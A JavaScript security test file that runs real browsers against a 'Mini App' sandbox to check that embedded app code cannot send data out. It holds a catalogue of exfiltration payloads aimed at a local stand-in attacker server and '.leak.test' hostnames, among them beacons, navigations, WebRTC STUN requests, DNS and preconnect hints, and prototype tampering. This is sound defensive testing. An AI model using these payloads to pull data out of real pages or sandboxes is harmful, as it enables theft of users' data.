/**
 * Real browsers try to send data out of a Mini App.
 * Run: node --test tests/Frontend/mini-app-sandbox.test.cjs
 * Browsers are needed once: npx playwright install chromium firefox webkit. A missing browser is skipped.
 */
const assert = require( 'node:assert/strict' );
const dgram = require( 'node:dgram' );
const fs = require( 'node:fs' );
const http = require( 'node:http' );
const os = require( 'node:os' );
const path = require( 'node:path' );
const { describe, test } = require( 'node:test' );
const playwright = require( 'playwright' );

const source = fs.readFileSync( path.resolve( __dirname, '../../assets/src/js/frontend/mini-app-run.js' ), 'utf8' )
	.replace( /^export /gm, '' )
	.replace( /^import .*$/gm, '' )
	.split( 'const miniAppRunner =' )[ 0 ];

// Code of the attacks. In all of them: U is the url of the attacker, STUN its UDP port, RTC the code of webrtc as text.
const webrtc = ( W, STUN ) => {
	const p = new W.RTCPeerConnection( { iceServers: [ { urls: `stun:127.0.0.1:${ STUN }` } ] } );
	p.createDataChannel( 'x' );
	p.createOffer().then( ( offer ) => p.setLocalDescription( offer ) );
};
/* global U, STUN, RTC, getRTC */
const addChild = ( srcdoc ) => {
	const child = document.createElement( 'iframe' );
	if ( srcdoc ) {
		child.srcdoc = srcdoc;
	}
	document.body.append( child );
	return child;
};
const ATTACKS = {
	fetch: () => fetch( U ),
	image: () => {
		new Image().src = U;
	},
	beacon: () => navigator.sendBeacon( U ),
	websocket: () => new WebSocket( U.replace( 'http', 'ws' ) ),
	location: () => {
		location.href = U;
	},
	location_replace: () => location.replace( U ),
	meta_refresh: () => document.head.insertAdjacentHTML( 'beforeend', `<meta http-equiv="refresh" content="0;url=${ U }">` ),
	link: () => {
		document.body.innerHTML = `<a href="${ U }">go</a>`;
		document.querySelector( 'a' ).click();
	},
	link_blank: () => {
		document.body.innerHTML = `<a href="${ U }" target="_blank">go</a>`;
		document.querySelector( 'a' ).click();
	},
	real_click: () => {
		document.body.innerHTML = `<a id="go" href="${ U }">go</a>`;
	},
	form: () => {
		document.body.innerHTML = `<form action="${ U }"></form>`;
		document.querySelector( 'form' ).submit();
	},
	window_open: () => window.open( U ),
	top_navigation: () => {
		top.location = U;
	},
	parent_navigation: () => {
		parent.location = U;
	},
	html_handler: () => {
		document.body.innerHTML = `<img src="x" onerror="fetch('${ U }');location.href='${ U }'">`;
	},
	child_iframe: () => {
		addChild().src = U;
	},
	child_navigation: () => addChild( `<meta http-equiv="refresh" content="0;url=${ U }"><script>location.href='${ U }'</script>` ),
	blob_navigation: () => {
		location = URL.createObjectURL( new Blob( [ `<script>fetch('${ U }')</script>` ], { type: 'text/html' } ) );
	},
	resource_hints: () => [ 'prefetch', 'preconnect', 'preload', 'modulepreload', 'stylesheet' ].forEach( ( rel ) => {
		document.head.append( Object.assign( document.createElement( 'link' ), { rel, href: U, as: 'image' } ) );
	} ),
	css: () => document.head.insertAdjacentHTML( 'beforeend', `<style>@import url(${ U });body{background:url(${ U })}</style>` ),
	webrtc: () => getRTC( window, STUN ),
	// Child documents have their own RTCPeerConnection.
	webrtc_child: () => getRTC( addChild().contentWindow, STUN ),
	webrtc_child_script: () => addChild( `<script>(${ RTC })(window,${ STUN })</script>` ),
	webrtc_child_handler: () => addChild( `<img src="x" onerror="(${ RTC.replace( /"/g, '&quot;' ) })(window,${ STUN })">` ),
	webrtc_child_same_script: () => {
		// The only script the CSP allows, run again in a child document.
		if ( ! window.name ) {
			const child = document.createElement( 'iframe' );
			child.name = 'child';
			child.srcdoc = `<script>${ [ ...document.scripts ].pop().text }</script>`;
			document.body.append( child );
		}
		getRTC( window, STUN );
	},
};
// Must leak with one plain iframe, otherwise the test proves nothing.
const CONTROL = [ 'location', 'location_replace', 'meta_refresh', 'link', 'real_click' ];
// Firefox does not send to a STUN server on localhost.
const CONTROL_WEBRTC = [ 'webrtc', 'webrtc_child_script', 'webrtc_child_handler' ];

// Hints of browsers open a connection or ask DNS without a request: the host name carries the data.
const HINTS = {
	hint_preconnect: () => document.head.append( Object.assign( document.createElement( 'link' ), { rel: 'preconnect', href: U } ) ),
	hint_dns: () => document.head.append( Object.assign( document.createElement( 'link' ), { rel: 'dns-prefetch', href: U } ) ),
	hint_html: () => {
		document.body.innerHTML = `<link rel="preconnect" href="${ U }">`;
	},
	hint_adjacent: () => document.body.insertAdjacentHTML( 'beforeend', `<LINK/rel="preconnect" href="${ U }">` ),
	hint_outer: () => {
		document.querySelector( 'p' ).outerHTML = `<link rel="preconnect" href="${ U }">`;
	},
	hint_fragment: () => document.body.append( document.createRange().createContextualFragment( `<link rel="preconnect" href="${ U }">` ) ),
	hint_shadow: () => {
		document.body.attachShadow( { mode: 'open' } ).innerHTML = `<link rel="preconnect" href="${ U }">`;
	},
	hint_unsafe: () => document.body.setHTMLUnsafe( `<link rel="preconnect" href="${ U }">` ),
	hint_namespace: () => {
		const link = document.createElementNS( 'http://www.w3.org/1999/xhtml', 'x:link' );
		link.setAttribute( 'rel', 'preconnect' );
		link.setAttribute( 'href', U );
		document.head.append( link );
	},
	hint_xml: () => document.head.append( document.adoptNode( new DOMParser()
		.parseFromString( `<x:link xmlns:x="http://www.w3.org/1999/xhtml" rel="preconnect" href="${ U }"/>`, 'text/xml' ).documentElement ) ),
	hint_document: () => {
		const link = document.implementation.createDocument( 'http://www.w3.org/1999/xhtml', 'link' ).documentElement;
		Object.assign( link, { rel: 'preconnect', href: U } );
		document.head.append( link );
	},
	hint_write: () => {
		document.write( '<li' );
		document.write( `nk rel="preconnect" href="${ U }">` );
	},
	hint_class: () => {
		const Hint = class extends HTMLLinkElement {};
		customElements.define( 'x-hint', Hint, { extends: 'link' } );
		document.head.append( Object.assign( new Hint(), { rel: 'preconnect', href: U } ) );
	},
	hint_child: () => addChild( `<link rel="preconnect" href="${ U }">` ),
	hint_child_document: () => {
		const child = addChild().contentDocument;
		child.head.append( Object.assign( child.createElement( 'link' ), { rel: 'preconnect', href: U } ) );
	},
	hint_changed_builtins: () => {
		// Each change alone can fail.
		[ () => {
			String.prototype.replace = function() {
				return this;
			};
		}, () => {
			RegExp.prototype.exec = () => null;
		}, () => {
			RegExp.prototype.test = () => false;
		} ].forEach( ( change ) => {
			try {
				change();
			} catch ( e ) {}
		} );
		document.body.innerHTML = `<link rel="preconnect" href="${ U }">`;
		document.head.append( Object.assign( document.createElement( 'link' ), { rel: 'preconnect', href: U } ) );
	},
	hint_changing_text: () => {
		let times = 0;
		document.body.innerHTML = { toString: () => times++ ? `<link rel="preconnect" href="${ U }">` : '' };
	},
	hint_anchor: () => {
		document.body.innerHTML = `<a href="${ U }">go</a>`;
	},
};
// These three do not leak with one iframe either.
const CONTROL_HINTS = Object.keys( HINTS ).filter( ( name ) => ! [ 'hint_child_document', 'hint_changing_text', 'hint_anchor' ].includes( name ) );

const listen = ( server ) => new Promise( ( resolve ) => server.listen( 0, '127.0.0.1', () => resolve( server.address().port ) ) );

const runAttacks = async ( browser, names, contained, host = '' ) => {
	const leaks = new Set();
	const pages = {};
	const attacker = http.createServer( ( req, res ) => {
		leaks.add( new URL( req.url, 'http://x' ).searchParams.get( 'name' ) );
		res.setHeader( 'Access-Control-Allow-Origin', '*' );
		res.end( 'ok' );
	} );
	const site = http.createServer( ( req, res ) => {
		res.setHeader( 'Content-Type', req.url.endsWith( '.js' ) ? 'text/javascript' : 'text/html' );
		res.end( pages[ req.url.slice( 1 ) ] || '' );
	} );
	const attackerPort = await listen( attacker );
	const sitePort = await listen( site );

	const attack = async ( name ) => {
		const udp = dgram.createSocket( 'udp4' );
		await new Promise( ( resolve ) => udp.bind( 0, '127.0.0.1', resolve ) );
		udp.on( 'message', () => leaks.add( name ) );

		const url = host ? `http://${ name.replace( /_/g, '-' ) }.${ host }/` : `http://127.0.0.1:${ attackerPort }/?name=${ name }`;
		const js = `const U='${ url }',STUN=${ udp.address().port };` +
			`const getRTC=${ webrtc },RTC=getRTC.toString(),addChild=${ addChild };lpApp.query('rows').then(${ ATTACKS[ name ] || HINTS[ name ] });`;
		const app = JSON.stringify( { app_id: 1, ui: { html: '<p>App</p>', js } } );
		// The control is the same app in one iframe with a common CSP.
		const mount = contained
			? `const runner=new MiniAppRunner();window.addEventListener('message',(e)=>runner.onMessage(e));runner.mount(document.querySelector('.lp-mini-app'));`
			: `const f=document.createElement('iframe');f.setAttribute('sandbox','allow-scripts');
				f.srcdoc='<!doctype html><head><meta http-equiv="Content-Security-Policy" content="default-src \\'none\\'; script-src \\'unsafe-inline\\'"></head><body><p>App</p><script>'
					+'const lpApp={query:async()=>parent.postMessage(1,"*")};'+app.ui.js.replace(/<(\\/?script)/g,'\\\\x3C$1')+'<\\/script></body>';
				window.addEventListener('message',()=>{window.ran=true});document.body.append(f);`;
		const script = `const app=${ app };document.querySelector('.lp-mini-app').dataset.app=JSON.stringify(app);
			window.lpAJAXG={fetchAJAX:(p,c)=>{window.ran=true;c.success({status:'success',data:{rows:[]}});c.completed()}};
			${ source }\n${ mount }`;
		pages[ name ] = `<!doctype html><body><div class="lp-mini-app"></div><script src="/${ name }.js"></script></body>`;
		pages[ `${ name }.js` ] = script;

		const context = await browser.newContext();
		try {
			const page = await context.newPage();
			await page.goto( `http://127.0.0.1:${ sitePort }/${ name }` );
			await page.waitForFunction( () => window.ran === true, null, { timeout: 5000 } )
				.catch( () => assert.fail( `The app of the attack "${ name }" did not run` ) );
			if ( 'real_click' === name ) {
				await page.waitForTimeout( 300 );
				await Promise.all( page.frames().map( ( frame ) => frame.locator( '#go' ).click( { timeout: 1000 } ).catch( () => {} ) ) );
			}
			await page.waitForTimeout( 1200 );
		} finally {
			await context.close();
			udp.close();
		}
	};

	try {
		for ( let i = 0; i < names.length; i += 5 ) {
			await Promise.all( names.slice( i, i + 5 ).map( attack ) );
		}
	} finally {
		attacker.close();
		site.close();
	}

	return [ ...leaks ].sort();
};

describe( 'Mini App containment', { concurrency: true }, () => {
	for ( const engine of [ 'chromium', 'firefox', 'webkit' ] ) {
		test( `${ engine }: a Mini App cannot send data out`, async ( t ) => {
			if ( ! fs.existsSync( playwright[ engine ].executablePath() ) ) {
				t.skip( `${ engine } is not installed` );
				return;
			}

			const browser = await playwright[ engine ].launch();
			try {
				const control = 'firefox' === engine ? CONTROL : [ ...CONTROL, ...CONTROL_WEBRTC ];
				assert.deepEqual( await runAttacks( browser, control, false ), [ ...control ].sort(), 'control: one iframe must leak' );
				assert.deepEqual( await runAttacks( browser, Object.keys( ATTACKS ), true ), [] );
			} finally {
				await browser.close();
			}
		} );
	}

	// Only Chromium can log the hosts it looks up.
	test( 'chromium: a host name in a resource hint cannot send data out', async ( t ) => {
		if ( ! fs.existsSync( playwright.chromium.executablePath() ) ) {
			t.skip( 'chromium is not installed' );
			return;
		}

		const folder = fs.mkdtempSync( path.join( os.tmpdir(), 'lp-mini-app-' ) );
		const getLeaks = async ( names, contained ) => {
			// Hints only work in the full browser with a normal profile. Names in .test do not exist.
			const log = path.join( folder, `${ contained }.json` );
			const context = await playwright.chromium.launchPersistentContext( path.join( folder, String( contained ) ), {
				channel: 'chromium',
				args: [ `--log-net-log=${ log }` ],
			} );
			try {
				await runAttacks( { newContext: async () => ( { newPage: () => context.newPage(), close: () => {} } ) }, names, contained, 'leak.test' );
			} finally {
				await context.close();
			}
			const text = fs.readFileSync( log, 'utf8' );
			return names.filter( ( name ) => text.includes( `${ name.replace( /_/g, '-' ) }.leak.test` ) );
		};
		try {
			const [ control, contained ] = await Promise.all( [ getLeaks( Object.keys( HINTS ), false ), getLeaks( Object.keys( HINTS ), true ) ] );
			t.diagnostic( `without protection: ${ control.join( ', ' ) }` );
			assert.deepEqual( CONTROL_HINTS.filter( ( name ) => ! control.includes( name ) ), [], 'control: one iframe must leak' );
			assert.deepEqual( contained, [] );
		} finally {
			fs.rmSync( folder, { recursive: true } );
		}
	} );
} );
